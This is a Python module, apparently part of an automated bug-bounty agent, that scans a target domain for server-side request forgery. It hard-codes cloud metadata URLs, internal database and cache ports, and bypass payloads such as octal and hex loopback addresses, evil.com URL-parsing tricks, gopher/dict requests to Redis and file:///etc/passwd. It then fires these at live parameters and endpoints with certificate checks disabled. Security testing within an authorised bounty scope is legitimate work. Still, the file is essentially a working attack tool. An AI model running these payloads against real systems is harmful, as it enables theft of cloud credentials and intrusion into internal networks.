"""
Bug Bounty Agent - SSRF (Server-Side Request Forgery) Attack Module
Force the server to make requests to internal services, cloud metadata, etc.
SSRF -> Cloud metadata = instant critical bounty.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# Cloud metadata endpoints
CLOUD_METADATA = {
    "aws": {
        "url": "http://169.254.169.254/latest/meta-data/",
        "detect": ["ami-id", "instance-id", "security-credentials", "iam"],
    },
    "gcp": {
        "url": "http://metadata.google.internal/computeMetadata/v1/",
        "detect": ["project-id", "service-accounts", "instance"],
    },
    "azure": {
        "url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "detect": ["compute", "vmId", "subscriptionId"],
    },
    "digitalocean": {
        "url": "http://169.254.169.254/metadata/v1/",
        "detect": ["droplet_id", "hostname"],
    },
}

# Internal service probes
INTERNAL_TARGETS = [
    "http://127.0.0.1:80",
    "http://127.0.0.1:8080",
    "http://127.0.0.1:443",
    "http://127.0.0.1:3000",
    "http://127.0.0.1:6379",    # Redis
    "http://127.0.0.1:27017",   # MongoDB
    "http://127.0.0.1:9200",    # Elasticsearch
    "http://127.0.0.1:5432",    # PostgreSQL
    "http://127.0.0.1:3306",    # MySQL
    "http://127.0.0.1:11211",   # Memcached
    "http://localhost:80",
    "http://0.0.0.0:80",
    "http://[::]:80",
]

# SSRF bypass techniques
SSRF_BYPASSES = [
    # IP variations for 127.0.0.1
    "http://0177.0.0.1/",           # Octal
    "http://0x7f000001/",           # Hex
    "http://2130706433/",           # Decimal
    "http://127.1/",               # Short form
    "http://127.0.1/",
    # DNS rebinding
    "http://spoofed.burpcollaborator.net/",
    # URL parsing confusion
    "http://127.0.0.1@evil.com/",
    "http://evil.com@127.0.0.1/",
    "http://127.0.0.1#@evil.com/",
    # Protocol smuggling
    "gopher://127.0.0.1:6379/_INFO",
    "dict://127.0.0.1:6379/INFO",
    "file:///etc/passwd",
    "file:///c:/windows/win.ini",
]

# Parameters likely to be SSRF-vulnerable
SSRF_PARAMS = [
    "url", "uri", "link", "href", "src", "source",
    "redirect", "redirect_url", "redirect_uri", "return", "return_url",
    "next", "target", "dest", "destination", "rurl",
    "feed", "rss", "path", "file", "document",
    "page", "folder", "dir", "load", "fetch",
    "proxy", "callback", "api", "endpoint",
    "image", "img", "avatar", "icon", "logo",
    "preview", "site", "html", "val", "validate",
    "domain", "host", "open", "nav", "navigation",
]


async def hunt_ssrf(domain: str, parameters: list = None, endpoints: list = None, callback_url: str = None) -> dict:
    """Full SSRF hunting pipeline."""
    results = {"findings": [], "tested": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Phase 1: Find SSRF-candidate parameters
    ssrf_candidates = []
    if parameters:
        for p in parameters:
            param_name = p.get("param", "").lower()
            if param_name in SSRF_PARAMS:
                ssrf_candidates.append(p)

    # Phase 2: Test each candidate with internal targets
    async def test_ssrf_param(param_info: dict, target_url: str, label: str):
        async with sem:
            url = param_info["url"]
            param = param_info["param"]
            try:
                # First get baseline
                baseline_url = f"{url}?{param}=https://example.com"
                baseline = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(
                    baseline_url, follow_redirects=True
                )
                results["tested"] += 1

                # Now test with SSRF target
                test_url = f"{url}?{param}={urllib.parse.quote(target_url)}"
                resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(
                    test_url, follow_redirects=True
                )
                results["tested"] += 1

                body = resp.content.decode('utf-8', errors='replace').lower()

                # Check for cloud metadata indicators
                for cloud, info in CLOUD_METADATA.items():
                    if target_url == info["url"]:
                        for indicator in info["detect"]:
                            if indicator.lower() in body:
                                results["findings"].append({
                                    "type": f"SSRF to {cloud.upper()} Cloud Metadata",
                                    "severity": "critical",
                                    "location": f"{url}?{param}=",
                                    "evidence": f"Server fetched {cloud.upper()} metadata endpoint. Found '{indicator}' in response. Full cloud compromise possible.",
                                    "payload": target_url,
                                    "remediation": "Block requests to metadata IPs (169.254.169.254). Use allowlists for outbound URLs.",
                                })
                                return

                # Check for internal service indicators
                internal_indicators = [
                    ("redis", "redis_version"),
                    ("elasticsearch", "cluster_name"),
                    ("mongodb", "mongodb"),
                    ("apache", "apache"),
                    ("nginx", "nginx"),
                    ("iis", "microsoft-iis"),
                ]
                for svc, indicator in internal_indicators:
                    if indicator in body:
                        results["findings"].append({
                            "type": "SSRF to Internal Service",
                            "severity": "high",
                            "location": f"{url}?{param}=",
                            "evidence": f"Server fetched internal URL. Service '{svc}' detected. Attacker can scan internal network.",
                            "payload": target_url,
                            "remediation": "Block requests to internal IPs. Implement URL allowlisting.",
                        })
                        return

                # Check if response is significantly different (might indicate SSRF)
                if abs(len(resp.content.decode('utf-8', errors='replace')) - len(baseline.text)) > 500 and resp.status_code == 200:
                    if len(resp.content.decode('utf-8', errors='replace')) > len(baseline.text):
                        results["findings"].append({
                            "type": "Potential SSRF (Response Change)",
                            "severity": "medium",
                            "location": f"{url}?{param}=",
                            "evidence": f"Response changed significantly ({len(resp.content.decode('utf-8', errors='replace'))} vs {len(baseline.text)} bytes) when pointing to {label}.",
                            "payload": target_url,
                            "remediation": "Investigate parameter for SSRF. Implement URL allowlisting.",
                        })
                        return

            except Exception:
                pass

    # Phase 3: Also discover URL-accepting endpoints
    url_endpoints = [
        "/api/fetch", "/api/proxy", "/api/preview", "/api/screenshot",
        "/proxy", "/fetch", "/redirect", "/load", "/preview",
        "/api/v1/fetch", "/api/v1/proxy", "/api/url",
    ]

    async def probe_url_endpoint(path: str):
        async with sem:
            full_url = f"{base_url}{path}"
            for target in list(CLOUD_METADATA.values())[:2]:  # AWS and GCP
                for method_name, method_kwargs in [
                    ("GET", {"params": {"url": target["url"]}}),
                    ("POST", {"json": {"url": target["url"]}}),
                    ("POST", {"data": {"url": target["url"]}}),
                ]:
                    try:
                        client = httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT)
                        if method_name == "GET":
                            resp = await client.get(full_url, **method_kwargs, follow_redirects=True)
                        else:
                            resp = await client.post(full_url, **method_kwargs, follow_redirects=True)
                        results["tested"] += 1
                        await client.aclose()

                        body = resp.content.decode('utf-8', errors='replace').lower()
                        for indicator in target["detect"]:
                            if indicator.lower() in body:
                                results["findings"].append({
                                    "type": "SSRF via URL Endpoint",
                                    "severity": "critical",
                                    "location": full_url,
                                    "evidence": f"Endpoint fetches arbitrary URLs. Cloud metadata accessed. Found '{indicator}'.",
                                    "payload": target["url"],
                                    "remediation": "Block metadata IPs. Implement strict URL allowlisting.",
                                })
                                return
                    except Exception:
                        pass

    # Run all tests
    tasks = []

    # Test existing parameters
    for param in ssrf_candidates[:10]:
        for cloud_info in CLOUD_METADATA.values():
            tasks.append(test_ssrf_param(param, cloud_info["url"], "cloud metadata"))
        for internal in INTERNAL_TARGETS[:5]:
            tasks.append(test_ssrf_param(param, internal, "internal service"))

    # Test bypass techniques on candidates
    for param in ssrf_candidates[:5]:
        for bypass in SSRF_BYPASSES[:5]:
            tasks.append(test_ssrf_param(param, bypass, "bypass"))

    # Probe URL-accepting endpoints
    for path in url_endpoints:
        tasks.append(probe_url_endpoint(path))

    if tasks:
        await asyncio.gather(*tasks)

    return results
